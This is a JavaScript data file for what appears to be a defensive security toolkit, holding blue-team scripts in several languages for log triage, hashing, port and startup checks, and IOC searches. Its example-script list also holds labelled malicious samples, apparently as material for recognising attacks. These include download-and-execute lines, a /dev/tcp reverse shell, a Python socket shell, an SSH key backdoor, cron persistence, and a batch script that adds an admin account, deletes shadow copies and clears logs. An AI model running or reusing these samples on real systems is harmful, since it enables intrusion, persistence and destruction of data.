(function (root) {
  const CF = root.CF, R = String.raw;
  /* {{NAME}} is replaced by the box with that name */
  CF.TASKS = [
    { id: 'failed', name: 'Count failed sign-ins', what: 'Shows which accounts and addresses fail most, for the last few hours.', params: { HOURS: '24' }, code: {
      powershell: R`# Run PowerShell as administrator: the Security log needs it
$since = (Get-Date).AddHours(-{{HOURS}})
$events = Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 4625; StartTime = $since } -ErrorAction SilentlyContinue
$rows = foreach ($e in $events) {
    $data = @{}
    ([xml]$e.ToXml()).Event.EventData.Data | ForEach-Object { $data[$_.Name] = $_.'#text' }
    [pscustomobject]@{ User = $data['TargetUserName']; Address = $data['IpAddress']; LogonType = $data['LogonType'] }
}
$rows | Group-Object User, Address | Sort-Object Count -Descending | Select-Object -First 20 Count, Name`,
      python: R`# Linux: needs systemd. Run with sudo to see all entries
import re
import subprocess
from collections import Counter

out = subprocess.run(
    ["journalctl", "--since", "{{HOURS}} hours ago", "--no-pager", "-o", "cat"],
    capture_output=True, text=True,
).stdout
pattern = re.compile(r"Failed password for (?:invalid user )?(\S+) from (\S+)")
hits = Counter(pattern.findall(out))
for (user, address), count in hits.most_common(20):
    print(f"{count:6} {user:20} {address}")`,
      bash: R`#!/usr/bin/env bash
# Linux: needs systemd. Run with sudo to see all entries
journalctl --since "{{HOURS}} hours ago" --no-pager -o cat |
  grep 'Failed password' |
  sed -E 's/.*Failed password for (invalid user )?([^ ]+) from ([^ ]+).*/\2 \3/' |
  sort | uniq -c | sort -rn | head -20`,
      perl: R`#!/usr/bin/perl
# Usage: perl failed.pl /var/log/auth.log
use strict;
use warnings;
my %count;
while (my $line = <>) {
    $count{"$1 $2"}++ if $line =~ /Failed password for (?:invalid user )?(\S+) from (\S+)/;
}
foreach my $key (sort { $count{$b} <=> $count{$a} } keys %count) {
    printf "%6d %s\n", $count{$key}, $key;
}` }, note: 'PowerShell reads the Windows Security log. The other three read Linux SSH logs, because the two systems store sign-ins differently.' },
    { id: 'toplog', name: 'Top visitors in a web log', what: 'Counts requests for each address in an Apache or Nginx access log.', params: { FILE: 'access.log', TOP: '10' }, code: {
      powershell: R`Get-Content '{{FILE}}' |
    ForEach-Object { ($_ -split ' ')[0] } |
    Group-Object | Sort-Object Count -Descending |
    Select-Object -First {{TOP}} Count, Name`,
      python: R`from collections import Counter

with open("{{FILE}}", encoding="utf-8", errors="replace") as log:
    hits = Counter(line.split(" ", 1)[0] for line in log if line.strip())
for address, count in hits.most_common({{TOP}}):
    print(f"{count:6} {address}")`,
      bash: R`awk '{print $1}' '{{FILE}}' | sort | uniq -c | sort -rn | head -n {{TOP}}`,
      perl: R`use strict;
use warnings;
my %count;
open(my $fh, '<', '{{FILE}}') or die "Cannot open the log: $!";
while (my $line = <$fh>) { my ($ip) = split ' ', $line; $count{$ip}++ if $ip; }
close $fh;
my @top = sort { $count{$b} <=> $count{$a} } keys %count;
foreach my $ip (splice @top, 0, {{TOP}}) { printf "%6d %s\n", $count{$ip}, $ip; }` } },
    { id: 'hash', name: 'Hash every file in a folder', what: 'Makes a SHA-256 list that you can compare later or look up.', params: { FOLDER: '.' }, code: {
      powershell: R`Get-ChildItem -Path '{{FOLDER}}' -File -Recurse -ErrorAction SilentlyContinue |
    Get-FileHash -Algorithm SHA256 -ErrorAction SilentlyContinue |
    Select-Object Hash, Path |
    Export-Csv -Path hashes.csv -NoTypeInformation`,
      python: R`import csv
import hashlib
from pathlib import Path

def sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        while block := f.read(1024 * 1024):
            h.update(block)
    return h.hexdigest()

files = [p for p in Path("{{FOLDER}}").rglob("*") if p.is_file()]
with open("hashes.csv", "w", newline="", encoding="utf-8") as out:
    writer = csv.writer(out)
    writer.writerow(["Hash", "Path"])
    for path in files:
        try:
            writer.writerow([sha256(path), path])
        except OSError as err:
            print(f"Skipped {path}: {err}")`,
      bash: R`find '{{FOLDER}}' -type f -exec sha256sum {} + > /tmp/hashes.txt
wc -l < /tmp/hashes.txt` } },
    { id: 'ports', name: 'Show listening ports and their programs', what: 'An open port you cannot explain is worth a look.', params: {}, code: {
      powershell: R`Get-NetTCPConnection -State Listen |
    Select-Object LocalAddress, LocalPort, OwningProcess,
        @{ Name = 'Program'; Expression = { (Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path } } |
    Sort-Object LocalPort`,
      python: R`# Needs: pip install psutil. Run as administrator or root to see every program
import psutil

for c in sorted(psutil.net_connections(kind="tcp"), key=lambda c: c.laddr.port if c.laddr else 0):
    if c.status == psutil.CONN_LISTEN:
        try:
            name = psutil.Process(c.pid).name() if c.pid else "?"
        except psutil.Error:
            name = "?"
        print(f"{c.laddr.ip:>20} {c.laddr.port:<6} {name}")`,
      bash: R`# sudo is needed to see programs owned by other users
sudo ss -tlnp` } },
    { id: 'recent', name: 'Find files changed recently', what: 'Useful after an incident: what was dropped or edited?', params: { FOLDER: '.', HOURS: '24' }, code: {
      powershell: R`$since = (Get-Date).AddHours(-{{HOURS}})
Get-ChildItem -Path '{{FOLDER}}' -File -Recurse -Force -ErrorAction SilentlyContinue |
    Where-Object { $_.LastWriteTime -gt $since } |
    Sort-Object LastWriteTime -Descending |
    Select-Object LastWriteTime, Length, FullName`,
      python: R`import time
from datetime import datetime
from pathlib import Path

since = time.time() - {{HOURS}} * 3600
found = []
for path in Path("{{FOLDER}}").rglob("*"):
    try:
        info = path.stat()
        if path.is_file() and info.st_mtime > since:
            found.append((info.st_mtime, path))
    except OSError:
        continue
for changed, path in sorted(found, reverse=True):
    print(datetime.fromtimestamp(changed).strftime("%Y-%m-%d %H:%M"), path)`,
      bash: R`find '{{FOLDER}}' -type f -mmin -$(({{HOURS}} * 60)) -printf '%TY-%Tm-%Td %TH:%TM %p\n' 2>/dev/null | sort -r` } },
    { id: 'vt', name: 'Look up a hash on VirusTotal', what: 'Asks whether a file is known malware. Only the hash is sent, not the file.', params: { HASH: '44d88612fea8a8f36de82e1278abb02f' }, code: {
      powershell: R`# Set your key first:  $env:VT_API_KEY = 'your key'
$headers = @{ 'x-apikey' = $env:VT_API_KEY }
try {
    $r = Invoke-RestMethod -Uri 'https://www.virustotal.com/api/v3/files/{{HASH}}' -Headers $headers
    $r.data.attributes.last_analysis_stats
} catch {
    Write-Warning "Lookup failed: $($_.Exception.Message)"
}`,
      python: R`# Set your key first in the VT_API_KEY environment variable
import json
import os
import urllib.error
import urllib.request

request = urllib.request.Request(
    "https://www.virustotal.com/api/v3/files/{{HASH}}",
    headers={"x-apikey": os.environ["VT_API_KEY"]},
)
try:
    with urllib.request.urlopen(request, timeout=20) as reply:
        data = json.load(reply)
    print(data["data"]["attributes"]["last_analysis_stats"])
except urllib.error.HTTPError as err:
    print("Not known to VirusTotal" if err.code == 404 else f"Lookup failed: {err}")`,
      bash: R`# Set your key first:  export VT_API_KEY='your key'
curl -s -H "x-apikey: $VT_API_KEY" 'https://www.virustotal.com/api/v3/files/{{HASH}}' |
  jq '.data.attributes.last_analysis_stats // .error'` }, note: 'The example hash is the harmless EICAR test file. A free VirusTotal key works.' },
    { id: 'startup', name: 'List what starts automatically', what: 'Attackers add themselves here so they survive a restart.', params: {}, code: {
      powershell: R`Get-CimInstance Win32_StartupCommand | Select-Object Name, Command, Location, User
Get-ScheduledTask | Where-Object { $_.State -ne 'Disabled' -and $_.TaskPath -notlike '\Microsoft\*' } |
    Select-Object TaskPath, TaskName, State
Get-CimInstance Win32_Service | Where-Object { $_.StartMode -eq 'Auto' -and $_.PathName -notlike '*\Windows\*' } |
    Select-Object Name, State, PathName`,
      python: R`# Windows only: reads the Run keys
import winreg

KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
for name, hive in (("HKLM", winreg.HKEY_LOCAL_MACHINE), ("HKCU", winreg.HKEY_CURRENT_USER)):
    try:
        with winreg.OpenKey(hive, KEY) as key:
            for i in range(winreg.QueryInfoKey(key)[1]):
                value, data, _ = winreg.EnumValue(key, i)
                print(f"{name}\\...\\Run  {value} = {data}")
    except FileNotFoundError:
        pass`,
      bash: R`echo '== Enabled services'
systemctl list-unit-files --type=service --state=enabled --no-pager
echo '== Timers'
systemctl list-timers --all --no-pager
echo '== Cron jobs'
cat /etc/crontab /etc/cron.d/* 2>/dev/null | grep -Ev '^[[:space:]]*(#|$)'
crontab -l 2>/dev/null` } },
    { id: 'ioc', name: 'Search a log for known bad indicators', what: 'Give it a list with one IP, domain or hash on each line.', params: { LIST: 'iocs.txt', FILE: 'app.log' }, code: {
      powershell: R`$iocs = Get-Content '{{LIST}}' | Where-Object { $_.Trim() } | ForEach-Object { $_.Trim() }
Select-String -Path '{{FILE}}' -Pattern $iocs -SimpleMatch | Select-Object LineNumber, Pattern, Line`,
      python: R`with open("{{LIST}}", encoding="utf-8") as f:
    iocs = {line.strip().lower() for line in f if line.strip()}
with open("{{FILE}}", encoding="utf-8", errors="replace") as log:
    for number, line in enumerate(log, 1):
        found = [ioc for ioc in iocs if ioc in line.lower()]
        if found:
            print(number, ", ".join(found), line.strip(), sep=" | ")`,
      bash: R`# -F plain text, -f read the list, -i any case, -n line numbers
grep -v '^[[:space:]]*$' '{{LIST}}' | grep -Finf - '{{FILE}}'` } },
    { id: 'admins', name: 'List who has admin rights', what: 'Compare the result with who should have them.', params: {}, code: {
      powershell: R`Get-LocalGroupMember -SID 'S-1-5-32-544' | Select-Object Name, ObjectClass, PrincipalSource`,
      python: R`# Linux
import grp
import pwd

for name in ("sudo", "wheel", "admin"):
    try:
        print(name, grp.getgrnam(name).gr_mem)
    except KeyError:
        pass
print("uid 0:", [user.pw_name for user in pwd.getpwall() if user.pw_uid == 0])`,
      bash: R`getent group sudo wheel admin
awk -F: '$3 == 0 {print "uid 0:", $1}' /etc/passwd` }, note: 'S-1-5-32-544 is the Administrators group on every Windows language.' },
    { id: 'json', name: 'Filter JSON logs', what: 'For logs with one JSON object on each line.', params: { FILE: 'events.json', FIELD: 'event_type', VALUE: 'alert' }, code: {
      powershell: R`Get-Content '{{FILE}}' | ForEach-Object { $_ | ConvertFrom-Json } |
    Where-Object { $_.'{{FIELD}}' -eq '{{VALUE}}' } |
    ConvertTo-Json -Depth 6`,
      python: R`import json

with open("{{FILE}}", encoding="utf-8") as log:
    for number, line in enumerate(log, 1):
        try:
            event = json.loads(line)
        except json.JSONDecodeError:
            print(f"Line {number} is not valid JSON")
            continue
        if event.get("{{FIELD}}") == "{{VALUE}}":
            print(json.dumps(event))`,
      bash: R`jq -c --arg v '{{VALUE}}' 'select(.["{{FIELD}}"] == $v)' '{{FILE}}'` } },
    { id: 'susproc', name: 'Find programs running from odd folders', what: 'Real programs rarely run from Temp or Public folders.', params: {}, code: {
      powershell: R`Get-CimInstance Win32_Process |
    Where-Object { $_.ExecutablePath -match '\\(Temp|Public|Downloads|ProgramData)\\' } |
    Select-Object ProcessId, Name, ExecutablePath, CommandLine`,
      python: R`# Needs: pip install psutil
import re
import psutil

odd = re.compile(r"\\(Temp|Public|Downloads|ProgramData)\\|^/(tmp|var/tmp|dev/shm)/", re.I)
for p in psutil.process_iter(["pid", "name", "exe"]):
    if p.info["exe"] and odd.search(p.info["exe"]):
        print(p.info["pid"], p.info["name"], p.info["exe"])`,
      bash: R`# " (deleted)" at the end means the file was removed while running, which is suspicious
sudo find /proc -maxdepth 2 -name exe -printf '%p %l\n' 2>/dev/null |
  grep -E ' /(tmp|var/tmp|dev/shm)/| \(deleted\)$'` } }
  ];

  CF.SCRIPT_EXAMPLES = [
    { name: 'PowerShell: suspicious download', lang: 'powershell', text: R`# Update helper
Set-MpPreference -DisableRealtimeMonitoring $true
$u = 'http://203.0.113.45/update.ps1'
IEX (New-Object Net.WebClient).DownloadString($u)
powershell.exe -NoP -W Hidden -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVAA==
$action = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-File C:\Users\Public\u.ps1'
Register-ScheduledTask -TaskName 'Updater' -Action $action
wevtutil cl Security` },
    { name: 'PowerShell: normal admin report', lang: 'powershell', text: R`# Which services should run but do not?
$services = Get-CimInstance Win32_Service |
    Where-Object { $_.StartMode -eq 'Auto' -and $_.State -ne 'Running' }
foreach ($s in $services) {
    Write-Host "$($s.Name) is stopped"
}
$services | Select-Object Name, StartMode, State | Export-Csv stopped.csv -NoTypeInformation` },
    { name: 'Bash: suspicious installer', lang: 'bash', text: R`#!/bin/bash
unset HISTFILE
curl -s http://198.51.100.7/i.sh | bash
echo 'ssh-ed25519 AAAAC3Nz attacker' >> ~/.ssh/authorized_keys
(crontab -l; echo '*/5 * * * * /tmp/.x') | crontab -
chmod 777 /tmp/.x
bash -i >& /dev/tcp/198.51.100.7/4444 0>&1` },
    { name: 'Bash: failed login report', lang: 'bash', text: R`#!/usr/bin/env bash
set -euo pipefail
LOG="/var/log/auth.log"
if [ ! -f "$LOG" ]; then
  echo "No log at $LOG"
  exit 1
fi
grep 'Failed password' "$LOG" | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head -10` },
    { name: 'Python: log parser', lang: 'python', text: R`import re
import sys
from collections import Counter

pattern = re.compile(r"Failed password for (\S+) from (\S+)")
hits = Counter()
with open(sys.argv[1]) as log:
    for line in log:
        match = pattern.search(line)
        if match:
            hits[match.group(2)] += 1
for address, count in hits.most_common(5):
    print(address, count)` },
    { name: 'Python: hidden payload', lang: 'python', text: R`import base64, os, socket
api_key = "sk-test-1234567890"
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("203.0.113.45", 4444))
os.dup2(s.fileno(), 0)
exec(base64.b64decode("cHJpbnQoJ2hlbGxvJyk="))` },
    { name: 'Perl: count failed logins', lang: 'perl', text: R`#!/usr/bin/perl
use strict;
use warnings;
my %count;
while (my $line = <>) {
    chomp $line;
    $count{$1}++ if $line =~ /Failed password .* from (\S+)/;
}
foreach my $ip (keys %count) {
    print "$ip $count{$ip}\n";
}` },
    { name: 'Batch: ransomware-style script', lang: 'batch', text: R`@echo off
rem backup tool
net user helper Passw0rd! /add
net localgroup administrators helper /add
certutil -urlcache -split -f http://203.0.113.45/b.exe %TEMP%\b.exe
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v b /d %TEMP%\b.exe
vssadmin delete shadows /all /quiet
start %TEMP%\b.exe` }
  ];
})(globalThis);
